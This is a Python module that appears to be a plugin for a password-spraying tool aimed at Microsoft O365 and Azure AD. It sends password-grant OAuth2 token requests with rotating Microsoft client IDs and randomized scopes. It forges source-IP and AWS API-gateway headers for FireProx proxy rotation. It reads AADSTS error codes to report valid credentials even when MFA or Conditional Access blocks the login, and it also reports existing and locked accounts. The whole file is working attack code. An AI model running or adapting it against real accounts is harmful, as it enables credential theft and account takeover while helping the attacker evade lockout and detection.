import requests
import random
import utils.utils as utils

requests.packages.urllib3.disable_warnings(requests.packages.urllib3.exceptions.InsecureRequestWarning)


# Microsoft AADSTS error codes and their meanings
# Reference: https://docs.microsoft.com/en-us/azure/active-directory/develop/reference-aadsts-error-codes
AADSTS_CODES = {
    "AADSTS50053": ("LOCKED", "Account locked"),
    "AADSTS50055": ("EXPIRED_PASS", "Password expired"),
    "AADSTS50057": ("DISABLED", "User disabled"),
    "AADSTS50126": ("INVALID_CREDS", "Invalid username or password"),
    "AADSTS50059": ("MISSING_TENANT", "Tenant for account doesn't exist"),
    "AADSTS50128": ("INVALID_DOMAIN", "Tenant for account doesn't exist"),
    "AADSTS50034": ("USER_NOT_FOUND", "User does not exist"),
    "AADSTS50079": ("VALID_MFA", "Response indicates MFA (Microsoft) must be onboarded"),
    "AADSTS50076": ("VALID_MFA", "Response indicates MFA (Microsoft)"),
    "AADSTS50158": ("SEC_CHAL", "Response indicates conditional access (MFA: DUO or other)"),
    "AADSTS500011": ("INVALID_RESOURCE", "Invalid resource name"),
    "AADSTS700016": ("INVALID_APPID", "Invalid application client ID"),
    "AADSTS53003": ("VALID_CAP", "Access blocked via Conditional Access Policies"),
}

# AADSTS codes that indicate VALID credentials (authentication succeeded but access blocked)
VALID_AADSTS_CODES = [
    "AADSTS500011",  # INVALID_RESOURCE - creds valid but resource invalid
    "AADSTS700016",  # INVALID_APPID - creds valid but app ID invalid
    "AADSTS50055",   # EXPIRED_PASS - creds valid but password expired
    "AADSTS50079",   # VALID_MFA - creds valid, MFA required
    "AADSTS50076",   # VALID_MFA - creds valid, MFA required
    "AADSTS50158",   # SEC_CHAL - creds valid, conditional access triggered
    "AADSTS53003",   # VALID_CAP - creds valid, blocked by Conditional Access Policy
    "AADSTS50057",   # DISABLED - creds valid but account disabled
]

# Valid OAuth2 scopes
SCOPES = [
    ".default",
    "openid",
    "profile",
    "offline_access",
]

# Valid resources for OAuth2 authentication
RESOURCES = [
    "https://graph.windows.net",
    "https://graph.microsoft.com",
]

# Valid Microsoft application client IDs
# Reference: https://github.com/secureworks/TokenMan#foci-application-client-id-map
CLIENT_IDS = [
    "a40d7d7d-59aa-447e-a655-679a4107e548",  # Accounts Control UI
    "f44b1140-bc5e-48c6-8dc0-5cf5a53c0e34",  # Microsoft Edge
    "e9c51622-460d-4d3d-952d-966a5b1da34c",  # Microsoft Edge (1)
    "ecd6b820-32c2-49b6-98a6-444530e5a77a",  # Microsoft Edge AAD BrokerPlugin
    "9ba1a5c7-f17a-4de9-a1f1-6178c8d51223",  # Microsoft Intune Company Portal
    "c0d2a505-13b8-4ae0-aa9e-cddd5eab0b12",  # Microsoft Power BI
    "22098786-6e16-43cc-a27d-191a01a1e3b5",  # Microsoft To-Do client
    "eb539595-3fe1-474e-9c1d-feb3625d1be5",  # Microsoft Tunnel
    "57336123-6e14-4acc-8dcf-287b6088aa28",  # Microsoft Whiteboard Client
    "ab9b8c07-8f02-4f72-87fa-80105867a763",  # OneDrive SyncEngine
    "4e291c71-d680-4d0e-9640-0a3358e31177",  # PowerApps
    "872cd9fa-d31f-45e0-9eab-6e460a02d1f1",  # Visual Studio
    "26a7ee05-5602-4d76-a7ba-eae8b7b67941",  # Windows Search
    # Legacy client IDs from original MSOL plugin
    "4345a7b9-9a63-4910-a426-35363201d503",  # Alternate (from Optiv's Go365)
    "1b730954-1685-4b74-9bfd-dac224a7b894",  # Azure AD PowerShell
    "0a7bdc5c-7b57-40be-9939-d4c5fc7cd417",  # Azure CLI
    "1950a258-227b-4e31-a9cf-717495945fc2",  # Azure PowerShell
]


def extract_error_code(error_description):
    """Extract the AADSTS error code from the error description.

    Args:
        error_description: Full error description from Microsoft

    Returns:
        The AADSTS error code (e.g., "AADSTS50126")
    """
    return error_description.split(":")[0].strip()


def get_random_scope():
    """Generate a random subset of OAuth2 scopes.

    Returns:
        Space-separated string of scopes
    """
    # Always include at least one scope, randomly include others
    selected = [".default"]
    for scope in SCOPES[1:]:
        if random.random() > 0.5:
            selected.append(scope)
    return " ".join(selected)


def o365_authenticate(url, username, password, useragent, pluginargs):
    """Authenticate against Microsoft O365 using OAuth2.

    This function attempts to authenticate a user against Microsoft's OAuth2
    endpoint and parses the response for various success/failure conditions.

    Args:
        url: Base URL (proxy URL or direct endpoint)
        username: Email address to authenticate
        password: Password to attempt
        useragent: User agent string
        pluginargs: Plugin-specific arguments including custom headers

    Returns:
        Dictionary with keys:
            - result: "success", "failure", or "potential"
            - error: Boolean indicating if an error occurred
            - output: Human-readable result message
            - valid_user: Boolean indicating if user exists
    """
    data_response = {
        'result': None,
        'error': False,
        'output': "",
        'valid_user': False
    }

    # Select random client_id and resource for each request
    client_id = random.choice(CLIENT_IDS)
    resource = random.choice(RESOURCES)
    scope = get_random_scope()

    # Build OAuth2 request body
    body = {
        'resource': resource,
        'client_id': client_id,
        'grant_type': 'password',
        'username': username,
        'password': password,
        'scope': scope,
    }

    # Generate spoofed headers for FireProx
    spoofed_ip = utils.generate_ip()
    amazon_id = utils.generate_id()
    trace_id = utils.generate_trace_id()

    headers = {
        "X-My-X-Forwarded-For": spoofed_ip,
        "x-amzn-apigateway-api-id": amazon_id,
        "X-My-X-Amzn-Trace-Id": trace_id,
        "User-Agent": useragent,
        "Accept": "application/json",
        "Content-Type": "application/x-www-form-urlencoded",
    }

    # Add any custom headers from pluginargs
    headers = utils.add_custom_headers(pluginargs, headers)

    try:
        # Make the OAuth2 token request
        resp = requests.post(
            f"{url}/common/oauth2/token",
            headers=headers,
            data=body,
            timeout=30
        )

        if resp.status_code == 200:
            # Successful authentication - valid credentials!
            data_response['result'] = "success"
            data_response['output'] = f"[+] SUCCESS: {username}:{password}"
            data_response['valid_user'] = True

        else:
            # Parse the error response
            try:
                response = resp.json()
                error_desc = response.get("error_description", "Unknown error")
                error_code = extract_error_code(error_desc)
            except (ValueError, KeyError):
                data_response['result'] = "failure"
                data_response['output'] = f"[-] ERROR: Unable to parse response for {username}"
                data_response['error'] = True
                return data_response

            # Check for known AADSTS codes
            matched_code = None
            for code in AADSTS_CODES.keys():
                if code in error_desc:
                    matched_code = code
                    break

            if matched_code:
                code_info = AADSTS_CODES[matched_code]
                code_type = code_info[0]
                code_msg = code_info[1]

                if matched_code in VALID_AADSTS_CODES:
                    # Valid credentials but blocked by policy/MFA/etc
                    data_response['result'] = "success"
                    data_response['output'] = f"[+] SUCCESS ({error_code}): {username}:{password} - NOTE: {code_msg}"
                    data_response['valid_user'] = True

                elif matched_code == "AADSTS50126":
                    # Invalid credentials - but user may exist
                    data_response['result'] = "failure"
                    data_response['output'] = f"[-] FAILURE ({error_code}): Invalid username or password. Username: {username} could exist"
                    # Don't set valid_user since we can't confirm user exists

                elif matched_code in ["AADSTS50128", "AADSTS50059"]:
                    # Tenant doesn't exist for this account
                    data_response['result'] = "failure"
                    data_response['output'] = f"[-] FAILURE ({error_code}): Tenant for account {username} is not using AzureAD/Office365"

                elif matched_code == "AADSTS50034":
                    # User not found
                    data_response['result'] = "failure"
                    data_response['output'] = f"[-] FAILURE ({error_code}): User {username} does not exist"

                elif matched_code == "AADSTS50053":
                    # Account locked - potential valid user
                    data_response['result'] = "potential"
                    data_response['output'] = f"[?] WARNING ({error_code}): The account {username} appears to be locked"
                    data_response['valid_user'] = True  # Locked accounts are valid users

                else:
                    # Other known error
                    data_response['result'] = "failure"
                    data_response['output'] = f"[-] FAILURE ({error_code}): {code_msg} for {username}"

            else:
                # Unknown AADSTS code
                data_response['result'] = "failure"
                data_response['output'] = f"[-] FAILURE ({error_code}): Unknown error for user {username}"

    except requests.exceptions.Timeout:
        data_response['error'] = True
        data_response['result'] = "failure"
        data_response['output'] = f"[-] ERROR: Request timed out for {username}"

    except requests.exceptions.ConnectionError as e:
        data_response['error'] = True
        data_response['result'] = "failure"
        data_response['output'] = f"[-] ERROR: Connection failed for {username} - {str(e)}"

    except Exception as ex:
        data_response['error'] = True
        data_response['result'] = "failure"
        data_response['output'] = f"[-] ERROR: {str(ex)} for {username}"

    return data_response
